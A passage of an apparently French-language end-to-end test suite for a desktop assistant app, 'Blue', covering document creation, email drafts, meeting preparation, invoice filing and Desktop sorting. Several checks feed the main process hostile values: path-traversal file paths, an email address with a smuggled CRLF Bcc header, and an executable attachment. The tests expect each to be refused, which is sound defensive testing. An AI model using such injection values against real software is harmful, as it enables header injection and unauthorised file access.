      chk(/Compte rendu\.docx/.test(carteD) && /2 points de liste/.test(carteD) && !fs.existsSync(f('Compte rendu.docx')) && /Avec quel contenu \?/.test(sansContenu)
        && /Je crée ce document Word dans Documents/.test(carteCopie) && /Document\.docx/.test(carteCopie) && /1 titre, 1 paragraphe · depuis ce que vous avez copié/.test(carteCopie)
        && forge.slice(0, 9).every(x => x === 'refusé') && forge[9] === 'créé : notes-reunion (2).pptx' && fs.existsSync(f('notes-reunion (2).pptx')) && !fs.existsSync(path.join(tmp, 'forge.docx')) && !fs.existsSync(f('forge.docx')),
        'un texte écrit après « avec : » fait le document (des « ; » font une liste), annulé il ne se crée pas ; sans contenu, il le demande ; « fais un Word de ce que j\'ai copié » part du presse-papiers ; le processus principal refuse un autre type, une mauvaise extension, un chemin qui sort, un texte trop long ou vide, et ne remplace jamais un fichier (« (2) »)', { carteD, sansContenu, carteCopie, forge });
      /* le courriel : la pièce jointe d'un dossier permis, dans un brouillon que la messagerie ouvre */
      const nC = (await courriels()).length;
      r = await dire('Envoie un mail à paul@exemple.fr avec notes-reunion.pptx en pièce jointe : objet Compte rendu, message Bonjour Paul, voici la présentation.');
      const carteC = r, avantC2 = (await courriels()).length; await confirmer(); r = await lireFin(/puis envoyez-le\./);
      const cj = (await courriels()).pop() || {}; let emlLu = ''; try { emlLu = fs.readFileSync(cj.fichier, 'latin1'); } catch (e) { }
      const jointLu = Buffer.from((((emlLu.split(/\r\n--[^\r\n]+\r\n/)[2] || '').split('\r\n\r\n')[1] || '').split('\r\n--')[0] || '').replace(/\r\n/g, ''), 'base64');
      chk(/J'ouvre votre messagerie sur ce message/.test(carteC) && /À paul@exemple\.fr/.test(carteC) && /Objet : Compte rendu · 1 pièce jointe : notes-reunion\.pptx · « Bonjour Paul, voici la présentation\. »/.test(carteC) && avantC2 === nC && /Votre messagerie s'ouvre sur le message/.test(r)
        && cj.ou === 'fichier' && path.dirname(cj.fichier || '') === path.join(donnees, 'courriels') && /^X-Unsent: 1\r\nTo: paul@exemple\.fr\r\nSubject: Compte rendu\r\n/.test(emlLu) && /filename="notes-reunion\.pptx"/.test(emlLu)
        && jointLu.equals(fs.readFileSync(f('notes-reunion.pptx'))) && (await app.evaluate(() => global.blueEtat.ouverts.slice(-1)[0])) === cj.fichier,
        '« envoie un mail à … avec notes-reunion.pptx en pièce jointe : objet …, message … » : une carte (le destinataire, l\'objet, la pièce jointe, le début du texte), rien avant « Ouvrir » ; puis un brouillon que la messagerie ouvre, la pièce jointe identique au fichier', { carteC, r, cj, joint: jointLu.length });
      r = await dire('Écris un mail à awa@exemple.fr pour lui dire que la réunion est décalée à jeudi'); r = await confirmer();
      const cl = (await courriels()).pop() || {};
      fs.writeFileSync(f('outil.exe'), 'x');
      const forgeC = await page.evaluate(async () => {
        const essai = async o => { try { await window.bureau.courriel.preparer(Object.assign({ a: ['paul@exemple.fr'], objet: 'x', corps: 'y', pieces: [] }, o)); return 'accepté'; } catch (e) { return String(e && e.message || e).replace(/^Error invoking remote method '[^']+': (Error: )?/, ''); } };
        return [await essai({ pieces: [{ r: 0, p: '../donnees/blue.json' }] }), await essai({ pieces: [{ r: 0, p: 'outil.exe' }] }), await essai({ a: ['paul@exemple.fr\r\nBcc: x@exemple.fr'] }), await essai({ pieces: [{ r: 0, p: 'absent.pdf' }] })];
      });
      const apresForgeC = (await courriels()).length;
      chk(cl.ou === 'lien' && cl.url === 'mailto:awa@exemple.fr?body=' + encodeURIComponent('La réunion est décalée à jeudi') && forgeC.every(x => x !== 'accepté') && /un programme ne se joint pas/.test(forgeC[1]) && apresForgeC === nC + 2 && recus.length === avantO,
        'sans pièce jointe, la messagerie s\'ouvre par une adresse « mailto: » ; le processus principal refuse une pièce hors des dossiers permis, un programme, une adresse qui porte un autre en-tête, un fichier absent ; rien de tout cela n\'est parti vers l\'IA', { cl, forgeC, apresForgeC, envois: recus.length - avantO });
      try { fs.unlinkSync(f('outil.exe')); } catch (e) { }
    }

    console.log('═══ LE FIL D\'UNE RÉUNION, « MA JOURNÉE », LE DÉPÔT QUI PROPOSE');
    {
      /* le propriétaire valide ces trois propositions (13/11/2026). Tout se lit et se fait sur le poste : une réunion de
         l'agenda se prépare (son dossier, l'ordre du jour, les notes), se rejoint (le lien que l'agenda porte), puis son
         compte rendu se rédige depuis les notes, s'envoie aux participants et rappelle ses actions, chacun par sa carte */
      const avantF = recus.length, utc = ms => new Date(ms).toISOString().replace(/[-:]|\.\d+/g, ''), now = Date.now(), d1 = now + 45 * 6e4, d0 = now - 2 * 36e5;
      const calendrier = evts => ['BEGIN:VCALENDAR', 'VERSION:2.0'].concat(...evts.map(e => ['BEGIN:VEVENT'].concat(e, ['END:VEVENT'])), ['END:VCALENDAR']).join('\r\n');
      const TEAMS = 'https://teams.microsoft.com/l/meetup-join/19%3ameeting_essai/0';
      fs.writeFileSync(f('agenda.ics'), calendrier([
        ['UID:f1', 'DTSTART:' + utc(d1), 'DTEND:' + utc(d1 + 36e5), 'SUMMARY:Comité de pilotage', 'LOCATION:Salle B', 'ATTENDEE:mailto:paul@exemple.fr', 'ATTENDEE:mailto:awa@exemple.fr', 'DESCRIPTION:Rejoindre : ' + TEAMS],
        ['UID:f0', 'DTSTART:' + utc(d0), 'DTEND:' + utc(d0 + 36e5), 'SUMMARY:Point budget', 'ATTENDEE:mailto:awa@exemple.fr']]));
      const iso = ms => { const d = new Date(ms); return d.getFullYear() + '-' + String(d.getMonth() + 1).padStart(2, '0') + '-' + String(d.getDate()).padStart(2, '0'); };
      const dos1 = 'Réunions/' + iso(d1) + ' Comité de pilotage', dos0 = 'Réunions/' + iso(d0) + ' Point budget', reunions = () => app.evaluate(() => (global.blueEtat.reunions || []).slice());
      const gestesFil = () => page.evaluate(() => { const r = [...document.querySelectorAll('#blueIle .blue-rep')].pop(); return r ? [...r.querySelectorAll('[data-href],[data-demander],[data-poser]')].map(b => [b.dataset.l || b.textContent.replace(/\s*›\s*$/, ''), b.dataset.href ? 'lien' : b.dataset.demander ? 'demande' : 'pose', b.dataset.demander || b.dataset.poser || '']) : []; });
      const cliquer = lb => page.evaluate(lb => { const b = [...document.querySelectorAll('#blueIle .blue-rep [data-href],#blueIle .blue-rep [data-demander],#blueIle .blue-rep [data-poser]')].filter(x => (x.dataset.l || x.textContent).startsWith(lb)).pop(); if (b) b.click(); return !!b; }, lb);
      /* la carte qu'un geste fait venir : on attend ses boutons (sa phrase est alors écrite), puis on la lit */
      const carteVenue = async () => { await page.waitForSelector('#blueIle .blue-log > div:last-child .blue-carte [data-ok]', { timeout: 8000 }).catch(() => null); return page.evaluate(() => ([...document.querySelectorAll('#blueIle .blue-rep')].pop() || {}).textContent || ''); };
      /* des listes sur lesquelles on agit : au bout d'un rendez-vous de la semaine, « Préparer » (à venir, avec des
         participants) et « Rejoindre » (son lien, dans les vingt-quatre heures) ; rien au bout d'un rendez-vous passé ;
         « Préparer » fait venir la carte du fil de la réunion (laissée là : la demande suivante prend la parole) */
      const finSem = (() => { const w = new Date().getDay(), d = new Date(); d.setHours(0, 0, 0, 0); d.setDate(d.getDate() + (w === 0 ? 1 : 8 - w)); return d.getTime(); })();
      r = await dire('Qu\'est-ce que j\'ai ' + (d1 < finSem ? 'cette semaine' : 'la semaine prochaine') + ' ?');
      const la = await lignesRep(), lComite = la.find(l => /Comité de pilotage/.test(l.t)), lBudget = la.find(l => /Point budget/.test(l.t));
      const clicPrep = await cliquerSur(/Comité de pilotage/, 'Préparer'), cartePrep = clicPrep ? await carteVenue() : '';
      chk(!!lComite && lComite.g.map(g => g[0] + ':' + g[1]).join() === 'Préparer:demande,Rejoindre:lien' && /^Prépare ma réunion de \d{1,2}h(\d\d)? le \d{1,2}\/\d{1,2}$/.test(lComite.g[0][2]) && (!lBudget || !lBudget.g.length)
        && /Je prépare « Comité de pilotage »/.test(cartePrep) && !fs.existsSync(f('Réunions')),
        'l\'agenda de la semaine : « Préparer » et « Rejoindre » au bout d\'une réunion à venir, rien au bout d\'un rendez-vous passé ; « Préparer » fait venir sa carte', { r, la, cartePrep });
      r = await dire('Prépare ma prochaine réunion');
      const carteF = r, avantPrep = fs.existsSync(f('Réunions'));
      await confirmer(); r = await lireFin(/dites « fais le compte rendu »\./);
      let ordre = null; try { ordre = dezip(fs.readFileSync(f(dos1 + '/Ordre du jour.docx'))); } catch (e) { }
      let notesF = ''; try { notesF = fs.readFileSync(f(dos1 + '/Notes.md'), 'utf8'); } catch (e) { }
      const gPrep = await gestesFil(), nRej = (await reunions()).length, clicRej = await cliquer('Rejoindre'); await attendre(800);
      const rej = (await reunions()).pop() || {};
      chk(/Je prépare « Comité de pilotage »/.test(carteF) && /Ordre du jour\.docx/.test(carteF) && /les 2 participants/.test(carteF) && /Notes\.md/.test(carteF) && !avantPrep && /C'est prêt, dans « Réunions\/.* Comité de pilotage » : l'ordre du jour et vos notes/.test(r)
        && !!ordre && /Ordre du jour : Comité de pilotage/.test(ordre['word/document.xml']) && /Salle B/.test(ordre['word/document.xml']) && /paul@exemple\.fr/.test(ordre['word/document.xml']) && /^# Notes : Comité de pilotage\n/.test(notesF) && /## Actions à suivre/.test(notesF)
        && gPrep.map(g => g[0] + ':' + g[1]).join() === 'Ouvrir l\'ordre du jour:lien,Rejoindre:lien' && clicRej && (await reunions()).length === nRej + 1 && rej.ou === 'rejoindre' && rej.url === TEAMS,
        '« prépare ma prochaine réunion » : une carte, rien avant « Préparer » ; puis son dossier dans « Réunions », l\'ordre du jour en Word (la date, le lieu, les participants) et « Notes.md » ; « Rejoindre » ouvre le lien Teams que l\'agenda porte', { avantPrep, clicRej, nRej, apres: (await reunions()).length, gPrep, rej, ordre: !!ordre, salle: !!ordre && /Salle B/.test(ordre['word/document.xml']), notes: notesF.slice(0, 40), r, carteF });
      const offertF = await cliquerAnnuler(), retire = !fs.existsSync(f(dos1));
      await app.evaluate(({ clipboard }) => clipboard.writeText('## Décisions\n\n- Le budget est validé.\n\n## Actions à suivre\n\n- Envoyer le devis à Paul\n- Réserver la salle\n\n## Divers\n\n- \n'));
      r = await dire('Fais le compte rendu de ma dernière réunion avec ce que j\'ai copié');
      const carteCR = r; await confirmer(); r = await lireFin(/est dans « Réunions\/.* Point budget »\./);
      const nomCR = 'Compte rendu Point budget ' + iso(d0) + '.docx'; let cr = null; try { cr = dezip(fs.readFileSync(f(dos0 + '/' + nomCR))); } catch (e) { }
      const gCR = await gestesFil(), xCR = cr ? cr['word/document.xml'] : '';
      chk(/^Annuler/.test(offertF || '') && retire && /Je rédige le compte rendu de « Point budget » en Word/.test(carteCR) && carteCR.includes(nomCR) && /depuis ce que vous avez copié · 2 actions à suivre/.test(carteCR)
        && /Compte rendu : Point budget/.test(xCR) && /Participants : awa@exemple\.fr\./.test(xCR) && /Le budget est validé\./.test(xCR) && /Réserver la salle/.test(xCR) && !/Divers/.test(xCR)
        && gCR.length === 3 && gCR[0][1] === 'lien' && /^Envoie un mail à awa@exemple\.fr avec « Compte rendu Point budget [\d-]+\.docx » en pièce jointe : objet Compte rendu Point budget, message Bonjour, /.test(gCR[1][2]) && /^Rappelle-moi (demain|lundi) à 9h : Envoyer le devis à Paul ; Réserver la salle$/.test(gCR[2][2]),
        '« Annuler » retire la réunion préparée (ses fichiers à la corbeille, son dossier) ; « fais le compte rendu de ma dernière réunion avec ce que j\'ai copié » : un Word dans le dossier de la réunion (ses participants, les notes, sans les parties vides), puis de quoi l\'envoyer aux participants et se rappeler ses deux actions', { offertF, retire, carteCR, r, gCR, cr: !!cr });
      const nC = (await app.evaluate(() => (global.blueEtat.courriels || []).length)), nRap = lesRappels().length;
      await cliquer('L\'envoyer aux participants');
      const carteEnv = await carteVenue(); await confirmer(); await lireFin(/puis envoyez-le\./);
      const env = (await app.evaluate(() => (global.blueEtat.courriels || []).slice(-1)[0])) || {}; let emlF = ''; try { emlF = fs.readFileSync(env.fichier, 'latin1'); } catch (e) { }
      await cliquer('Me rappeler les 2 actions');
      const carteAct = await carteVenue(); await confirmer(); await lireFin(/C'est noté/);
      const nouveaux = lesRappels().slice(nRap).map(x => x.texte);
      r = await dire('Rejoins ma réunion');
      const forgeF = await page.evaluate(async ([d0]) => { const essai = async (t, d) => { try { await window.bureau.agenda.rejoindre(t, d); return 'ouvert'; } catch (e) { return 'refusé'; } }; return [await essai('Point budget', d0), await essai('Inconnue', 123), await essai('Comité de pilotage', d0)]; }, [Math.floor(d0 / 1000) * 1000]);
      chk(/À awa@exemple\.fr/.test(carteEnv) && /Objet : Compte rendu Point budget · 1 pièce jointe : Compte rendu Point budget/.test(carteEnv) && env.ou === 'fichier' && /^X-Unsent: 1\r\nTo: awa@exemple\.fr\r\n/.test(emlF) && /filename="Compte rendu Point budget [\d-]+\.docx"/.test(emlF)
        && /Je programme ces 2 rappels/.test(carteAct) && nouveaux.join(' | ') === 'Envoyer le devis à Paul | Réserver la salle' && /J'ouvre « Comité de pilotage » \(teams\.microsoft\.com\)/.test(r) && ((await reunions()).pop() || {}).url === TEAMS && forgeF.every(x => x === 'refusé')
        && (await app.evaluate(() => (global.blueEtat.courriels || []).length)) === nC + 1 && recus.length === avantF,
        'd\'un clic chacun : le compte rendu part vers la carte du courriel (les participants, la pièce jointe), ses actions vers celle des rappels ; « rejoins ma réunion » ouvre la prochaine ; le processus principal n\'ouvre que le lien d\'un rendez-vous de l\'agenda qui en porte un ; rien n\'est parti vers l\'IA', { carteEnv, env, carteAct, nouveaux, r, forgeF, envois: recus.length - avantF });

      /* « ma journée », à la demande, puis d'elle-même à l'heure réglée, une fois par jour ; le point de la semaine, en Word */
      const finJour = new Date(); finJour.setHours(23, 59, 0, 0);
      const notaire = await page.evaluate(q => window.bureau.rappels.programmer({ quand: q, texte: 'appeler le notaire' }), Math.min(now + 3 * 36e5, finJour.getTime())).catch(() => null);
      r = await dire('Ma journée');
      const lJ = await lignesRep(), gJ = await gestesFil(), aujourdhui = new Date(d1).toDateString() === new Date().toDateString();
      const maintenant = new Date(), hDit = maintenant.getHours() + ':' + String(maintenant.getMinutes()).padStart(2, '0');
      reglage({ journee: hDit });
      const avantSignal = await page.evaluate(() => document.querySelectorAll('#blueIle .blue-rep').length);
      const dite = await page.evaluate(async () => { try { localStorage.removeItem('blue.bureau.journee'); } catch (e) { } if (!window.blueBureau) return 'absent'; await window.blueBureau.journee(); await window.blueBureau.journee(); return localStorage.getItem('blue.bureau.journee'); }).catch(e => 'échec : ' + e.message);
      await page.waitForFunction(n => [...document.querySelectorAll('#blueIle .blue-rep')].slice(n).some(x => /^Bonjour ! /.test(x.textContent)), avantSignal, { timeout: 15000, polling: 200 }).catch(() => {});
      await attendre(3500);
      const bonjours = await page.evaluate(n => [...document.querySelectorAll('#blueIle .blue-rep')].slice(n).filter(x => /^Bonjour ! /.test(x.textContent)).map(x => x.textContent.slice(0, 60)), avantSignal);
      reglage({ journee: '' }); const sansReglage = await page.evaluate(async () => { try { localStorage.removeItem('blue.bureau.journee'); } catch (e) { } if (!window.blueBureau) return 'absent'; await window.blueBureau.journee(); return localStorage.getItem('blue.bureau.journee'); }).catch(e => 'échec : ' + e.message);
      reglage();
      chk(/^\S+ \d+(er)? \S+\.\n\n/.test(r) && (!aujourdhui || /Vos rendez-vous :[\s\S]*Comité de pilotage \(Salle B\)/.test(r)) && /Vos rappels :[\s\S]*appeler le notaire/.test(r) && /Vos derniers fichiers :/.test(r) && (!aujourdhui || lJ.some(l => /Comité de pilotage/.test(l.t) && l.g.some(g => g[0] === 'Préparer' && /^Prépare ma réunion de \d+h(\d\d)? le \d+\/\d+$/.test(g[2])))) && lJ.some(l => l.g.some(g => g[0] === 'Ouvrir' && g[1] === 'lien'))
        && bonjours.length === 1 && dite === iso(Date.now()) && sansReglage === null && recus.length === avantF,
        '« ma journée » : les rendez-vous qui restent, les rappels du jour, les derniers fichiers, chaque réunion à préparer et chaque fichier à ouvrir d\'un clic au bout de sa ligne ; réglée (« journee »), elle se dit d\'elle-même à son heure, une seule fois par jour ; sans réglage, jamais ; rien ne part', { r, lJ, gJ, bonjours, dite, sansReglage });
      /* retiré aussitôt lu : lancée vers minuit, la suite l'entendait sonner à 23:59, au milieu d'une autre vérification (15/11/2026) */
      if (notaire && notaire.id) await page.evaluate(id => window.bureau.rappels.annuler(id), notaire.id).catch(() => {});
      r = await dire('Fais le point de ma semaine');
      const carteS = r; await confirmer(); r = await lireFin(/est créé dans Documents\./);
      const nomS = (/« (Point de la semaine du [^»]+\.docx) »/.exec(r) || [])[1] || ''; let sem = null; try { sem = dezip(fs.readFileSync(f(nomS))); } catch (e) { }
      const gS = await gestesFil(), xS = sem ? sem['word/document.xml'] : '';
      /* la réunion d'il y a deux heures est de cette semaine, sauf un lundi avant deux heures du matin */
      const lundiS = (() => { const d = new Date(); d.setHours(0, 0, 0, 0); d.setDate(d.getDate() - ((d.getDay() + 6) % 7)); return d.getTime(); })();
      chk(/Je crée ce document Word dans Documents/.test(carteS) && /Point de la semaine du \d+(er)? \S+\.docx/.test(carteS) && !!sem && /Ce que Blue a fait pour moi/.test(xS) && /Fichiers sur lesquels j'ai travaillé/.test(xS) && (d0 < lundiS || /Point budget/.test(xS)) && /À retenir/.test(xS)
        && gS.some(g => g[1] === 'pose' && /^Envoie un mail à  avec « Point de la semaine du .*\.docx » en pièce jointe : objet Point de la semaine/.test(g[2])),
        '« fais le point de ma semaine » : un Word avec les réunions passées, ce que Blue a fait (son journal) et les fichiers touchés, à compléter ; puis de quoi l\'envoyer, posé dans le champ', { carteS, r, gS, sem: !!sem });

      /* le dépôt qui propose : une facture se reconnaît à son nom ; une copie, datée, dans le dossier de son genre et de son mois */
      const avantDep = await page.evaluate(() => document.querySelectorAll('#blueIle .blue-rep').length);
      const depose = async (nom, contenu, date) => page.evaluate(async ([nom, contenu, date]) => {
        const i = window.blue.ile, fich = new File([contenu], nom, date ? { lastModified: date } : {}); i.swallow(fich, 400, 300);
        const t0 = performance.now(); while (i.view !== 'choose' && performance.now() - t0 < 8000) await new Promise(r => setTimeout(r, 100));
        i.discardDrop(); await new Promise(r => setTimeout(r, 300));
      }, [nom, contenu, date]);
      await depose('facture-edf.pdf', '%PDF-1.4\n1 0 obj << /Type /Page >> endobj\n%%EOF', new Date(2026, 9, 5, 12).getTime());
      await page.waitForFunction(n => [...document.querySelectorAll('#blueIle .blue-rep')].slice(n).some(x => /Je peux garder une copie/.test(x.textContent) && !window.blue.ile.engine.parle), avantDep, { timeout: 15000, polling: 200 }).catch(() => {});
      await page.evaluate(() => { window.blue.etats.pinned = true; window.blue.ouvrir(); }); await attendre(600);
      const propose = await page.evaluate(n => ([...document.querySelectorAll('#blueIle .blue-rep')].slice(n).filter(x => /Je peux garder une copie/.test(x.textContent)).pop() || {}).textContent || '', avantDep), gD = await gestesFil();
      await cliquer('Le ranger');
      const carteDep = await carteVenue(), avantGarde = fs.existsSync(f('Factures'));
      await confirmer(); r = await lireFin(/est dans « Factures\/2026-10 »\./);
      let garde = ''; try { garde = fs.readFileSync(f('Factures/2026-10/2026-10-05 facture-edf.pdf'), 'utf8'); } catch (e) { }
      await depose('schema.png', 'image', 0); await attendre(4000);
      const muet = await page.evaluate(n => [...document.querySelectorAll('#blueIle .blue-rep')].slice(n).filter(x => /Je peux garder une copie de « schema/.test(x.textContent)).length, avantDep);
      await page.evaluate(() => { window.blue.etats.pinned = true; window.blue.ouvrir(); }); await attendre(500);
      r = await dire('Range le fichier déposé'); const carteImg = r; await confirmer(); await lireFin(/est dans « Images »\./);
      const forgeD = await page.evaluate(async () => {
        const essai = async (nomF, dossier, nom) => { try { const x = await window.bureau.garder(new File(['x'], nomF), dossier, nom); return 'gardé : ' + x.nom; } catch (e) { return 'refusé'; } };
        return [await essai('outil.exe', { r: 0, p: 'Factures' }, 'outil.exe'), await essai('a.pdf', { r: 0, p: '../ailleurs' }, 'a.pdf'), await essai('a.pdf', { r: 0, p: 'Factures' }, '../a.pdf'), await essai('a.pdf', { r: 9, p: '' }, 'a.pdf'), await essai('a.pdf', { r: 0, p: 'Factures/2026-10' }, '2026-10-05 facture-edf.pdf')];
      });
      chk(/Je peux garder une copie de « facture-edf\.pdf » dans « Factures\/2026-10 », sous le nom « 2026-10-05 facture-edf\.pdf »\. Et vous rappeler son échéance\./.test(propose)
        && gD.map(g => g[0] + ':' + g[1]).join() === 'Le ranger:demande,Rappeler son échéance:pose' && gD[1][2] === 'Rappelle-moi le  de régler « 2026-10-05 facture-edf.pdf »' && /Je garde une copie de « facture-edf\.pdf » dans « Factures\/2026-10 »/.test(carteDep) && !avantGarde
        && /^%PDF-1\.4/.test(garde) && muet === 0 && /Je garde une copie de « schema\.png » dans « Images »/.test(carteImg) && fs.existsSync(f('Images/schema.png'))
        && forgeD.slice(0, 4).every(x => x === 'refusé') && forgeD[4] === 'gardé : 2026-10-05 facture-edf (2).pdf' && !fs.existsSync(path.join(tmp, 'ailleurs')) && recus.length === avantF,
        'une facture déposée : Blue propose d\'en garder une copie dans « Factures », par mois, son nom daté, et de rappeler son échéance ; une carte, puis la copie ; un autre fichier ne dérange pas et se range à la demande, par type ; le processus principal refuse un programme, un chemin qui sort, et ne remplace jamais un fichier ; rien ne part', { propose, gD, carteDep, garde: garde.slice(0, 12), muet, carteImg, forgeD });
    }

    console.log('═══ RANGER LE BUREAU, PAR TYPE');
    {
      /* le propriétaire, 13/11/2026 : « organiser mon bureau ». Le dossier Bureau n'est pas permis d'office : une carte le
         demande, et le processus principal n'ajoute que ce dossier-là ; puis une seule carte, un type par ligne ; rien
         n'est écrasé, les raccourcis et les programmes restent, « Annuler » remet tout à sa place ; rien ne part */
      const bur = path.join(tmp, 'Bureau'), b = n => path.join(bur, n), la = n => fs.existsSync(b(n));
      fs.mkdirSync(b('Projets'), { recursive: true }); fs.mkdirSync(b('Images'));
      [['rapport.docx', 'r'], ['notes.txt', 'n'], ['budget.xlsx', 'b'], ['photo.png', 'la nouvelle'], ['vacances.JPG', 'v'], ['contrat.pdf', 'c'], ['archive.zip', 'z'], ['Blue.lnk', 'l'], ['outil.exe', 'x'], ['.cache', 'h'], ['Projets/plan.pdf', 'p'], ['Images/photo.png', 'celle d\'avant']].forEach(([n, c]) => fs.writeFileSync(b(n), c));
      const racine = ['rapport.docx', 'notes.txt', 'budget.xlsx', 'photo.png', 'vacances.JPG', 'contrat.pdf', 'archive.zip', 'Blue.lnk', 'outil.exe'];
      const reglages = () => { try { return JSON.parse(fs.readFileSync(path.join(donnees, 'blue.json'), 'utf8')); } catch (e) { return {}; } };
      /* (01/12/2026) un type par ligne, son compte au bout : « Documents (2) rapport.docx, notes.txt » */
      const lignes = () => page.evaluate(() => { const c = [...document.querySelectorAll('#blueIle .blue-carte')].pop(); return c ? [...c.querySelectorAll('.blue-carte-l > .blue-coche')].map(x => { const n = x.querySelector('.blue-compte'), sp = x.querySelector('span'); return (x.querySelector('b') || {}).textContent + ' (' + (n ? n.textContent : '') + ') ' + (sp ? sp.textContent.replace(/\s+/g, ' ').trim() : ''); }) : []; });
      const tete = () => page.evaluate(() => { const c = [...document.querySelectorAll('#blueIle .blue-carte')].pop(), t = c && c.querySelector('.blue-carte-t'), ok = c && c.querySelector('[data-ok]'), n = c && c.querySelector('.blue-carte-n'); return { titre: t ? t.querySelector('b').textContent : null, sous: t ? t.querySelector('span').textContent : null, ok: ok ? ok.textContent : null, note: n ? n.textContent : null }; });
      const avantR = recus.length;
      r = await dire('Range mon bureau');
      const demande = r, permisAvant = reglages().bureau === true, racinesAvant = (await page.evaluate(() => window.bureau.config())).racines.length;
      await confirmer();
      /* la seconde carte arrive une fois sa phrase écrite : on l'attend (en millisecondes), puis on la lit */
      await page.waitForFunction(() => { const c = [...document.querySelectorAll('#blueIle .blue-carte')].pop(); return !!c && !!c.querySelector('[data-ok]') && /Documents/.test(c.textContent); }, null, { timeout: 8000, polling: 100 }).catch(() => {});
      const carteR = await page.evaluate(() => ([...document.querySelectorAll('#blueIle .blue-rep')].pop() || {}).textContent || ''), types = await lignes(), teteR = await tete(), racinesApres = (await page.evaluate(() => window.bureau.config())).racines.map(x => x.chemin), intact = racine.every(la) && !la('Documents') && !la('PDF');
      chk(/Je n'ai pas encore accès à votre bureau/.test(demande) && !permisAvant && racinesAvant === 1 && reglages().bureau === true && racinesApres.length === 2 && racinesApres[1] === bur
        && /Je range ces 7 fichiers de Bureau par type/.test(carteR) && /2 autres restent en place \(raccourcis, programmes, types que je ne classe pas\)/.test(carteR)
        && types.length === 5 && /^Documents \(2\)/.test(types[0]) && types.some(x => /^Images \(2\)/.test(x) && /photo\.png/.test(x) && /vacances\.JPG/.test(x)) && types.some(x => /^PDF \(1\)/.test(x)) && types.some(x => /^Tableurs \(1\)/.test(x)) && types.some(x => /^Archives \(1\)/.test(x)) && intact
        && teteR.titre === 'Ranger Bureau' && teteR.sous === '7 fichiers, chacun dans le dossier de son type' && teteR.ok === 'Ranger 7 fichiers' && teteR.note === 'Annulable pendant 30 s',
        '« range mon bureau » : d\'abord la carte qui permet le dossier Bureau (lui seul s\'ajoute aux dossiers permis), puis une seule carte, un type par ligne, avec ce qui reste en place ; rien ne bouge avant « Confirmer » ; depuis le 01/12/2026 la carte a son en-tête (« Ranger Bureau », combien), un compte par type, un bouton qui compte (« Ranger 7 fichiers ») et « Annulable pendant 30 s »', { demande, carteR, types, teteR, racinesApres, intact });
      await confirmer(); r = await lireFin(/pu l'être : .+\./);
      const range = la('Documents/rapport.docx') && la('Documents/notes.txt') && la('Tableurs/budget.xlsx') && la('Images/vacances.JPG') && la('PDF/contrat.pdf') && la('Archives/archive.zip') && !['rapport.docx', 'notes.txt', 'budget.xlsx', 'vacances.JPG', 'contrat.pdf', 'archive.zip'].some(la);
      const garde = la('photo.png') && fs.readFileSync(b('Images/photo.png'), 'utf8') === 'celle d\'avant' && la('Blue.lnk') && la('outil.exe') && la('.cache') && la('Projets/plan.pdf') && !la('PDF/plan.pdf');
      chk(range && garde && /C'est fait : 6 fichiers rangés dans « Documents », /.test(r) && /Un n'a pas pu l'être/.test(r),
        'après « Confirmer » : chaque fichier dans le dossier de son type ; une image du même nom déjà rangée n\'est pas écrasée (la nouvelle reste, et il le dit) ; le raccourci, le programme, le fichier caché et ce qui est dans un sous-dossier ne bougent pas', { r, range, garde, bureau: fs.readdirSync(bur) });
      const offert = await cliquerAnnuler(), revenu = racine.every(la) && !la('Documents') && !la('Tableurs') && !la('PDF') && !la('Archives') && la('Images/photo.png') && !la('Images/vacances.JPG');
      r = await dire('Range mes documents');
      chk(/^Annuler/.test(offert || '') && revenu && /de Documents par type/.test(r) && !/accès à votre bureau/.test(r) && recus.length === avantR,
        '« Annuler » remet les six fichiers à leur place et retire les dossiers créés pour eux (pas celui qui existait) ; « range mes documents » : un dossier déjà permis se range sans autre carte ; rien n\'est parti vers l\'IA', { offert, revenu, r, bureau: fs.readdirSync(bur), envois: recus.length - avantR });
      await page.evaluate(() => { const n = [...document.querySelectorAll('#blueIle .blue-carte [data-non]')].pop(); if (n) n.click(); }); await attendre(400);
      /* (01/12/2026, la carte telle que dessinée) un type se déplie sur ses fichiers : on en décoche un, il reste où il est ;
         le bouton et l'en-tête le comptent ; à la fin, le pied dit le bilan et son temps, chaque ligne ce qu'elle a rangé */
      {
        r = await dire('Range mon bureau');
        await page.waitForFunction(() => { const c = [...document.querySelectorAll('#blueIle .blue-carte')].pop(); return !!c && !!c.querySelector('[data-ok]:not(:disabled)') && !!c.querySelector('.blue-carte-t'); }, null, { timeout: 8000, polling: 100 }).catch(() => {});
        const clicG = sel => page.evaluate(s => { const c = [...document.querySelectorAll('#blueIle .blue-carte')].pop(), x = c && c.querySelector(s); if (x) x.click(); return !!x; }, sel);
        const sousD = await page.evaluate(() => { const c = [...document.querySelectorAll('#blueIle .blue-carte')].pop(); return c ? [...c.querySelectorAll('[data-sous="0"] .blue-sous-c')].map(l => l.textContent.trim()) : []; });
        await clicG('[data-deplier="0"]'); const iNotes = sousD.indexOf('notes.txt'); await clicG('input[data-s="0:' + iNotes + '"]');
        const teteG = await tete(), typesG = await lignes(), partielG = await page.evaluate(() => { const c = [...document.querySelectorAll('#blueIle .blue-carte')].pop(), g = c && c.querySelector('input[data-i="0"]'); return !!g && g.indeterminate; });
        await confirmer(); r = await lireFin(/pu l'être : .+\./);
        const piedG = await page.evaluate(() => { const c = [...document.querySelectorAll('#blueIle .blue-carte')].pop(), m = c && c.querySelector('.blue-carte-m'); return { mot: m ? m.textContent : null, bilan: m ? m.dataset.d || null : null, temps: m ? m.dataset.t || null : null, lignes: c ? [...c.querySelectorAll('.blue-carte-l > .blue-coche')].map(l => (l.querySelector('b') || {}).textContent + ':' + (l.dataset.etat || '-') + ':' + ((l.querySelector('em') || {}).textContent || '')).join('|') : '' }; });
        const resteG = la('notes.txt') && !la('Documents/notes.txt') && la('Documents/rapport.docx') && la('PDF/contrat.pdf');
        const offertG = await cliquerAnnuler(), revenuG = racine.every(la) && !la('Documents');
        chk(sousD.length === 2 && iNotes >= 0 && teteG.sous === '6 sur 7 fichiers, chacun dans le dossier de son type' && teteG.ok === 'Ranger 6 fichiers' && /^Documents \(1 sur 2\)/.test(typesG[0] || '') && partielG && resteG
          && /C'est fait : 5 fichiers rangés dans « Documents », /.test(r) && piedG.mot === 'Rangé.' && piedG.bilan === '5 fichiers dans 5 dossiers' && /^\d+,\d s$/.test(piedG.temps || '') && /^Documents:fait:1 rangé\|/.test(piedG.lignes) && /Images:rate:1 rangé sur 2/.test(piedG.lignes)
          && /^Annuler/.test(offertG || '') && revenuG && recus.length === avantR,
